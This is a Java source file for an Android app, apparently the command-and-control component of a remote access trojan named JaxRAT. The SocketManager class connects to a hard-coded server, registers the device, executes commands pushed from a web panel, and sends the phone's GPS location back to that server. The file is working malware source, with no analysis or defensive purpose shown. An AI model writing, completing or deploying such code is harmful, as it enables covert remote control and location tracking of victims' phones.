package com.ezax.agent;

import android.util.Log;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;
import org.json.JSONObject;
import java.net.URISyntaxException;

public class SocketManager {
    private static Socket mSocket;
    private static final String SERVER_URL = "http://192.168.1.60:5000"; 

    public static void connect(final JaxRATService service) {
        try {
            mSocket = IO.socket(SERVER_URL);
            
            mSocket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    mSocket.emit("device_connect", "HP-TEST-01");
                }
            });

            mSocket.on("kirim_perintah_dari_web", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    if (args.length > 0 && args[0] != null) {
                        String data = args[0].toString();
                        service.executeCommand(data);
                    }
                }
            });

            mSocket.connect();
        } catch (URISyntaxException e) {
            Log.e("JXR_SOCKET", "URL Error", e);
        }
    }

    public static void emitGps(JSONObject gpsData) {
        if (mSocket != null) {
            mSocket.emit("kirim_gps_ke_web", gpsData);
        }
    }

    public static void disconnect() {
        if (mSocket != null) { mSocket.disconnect(); mSocket.off(); }
    }
}
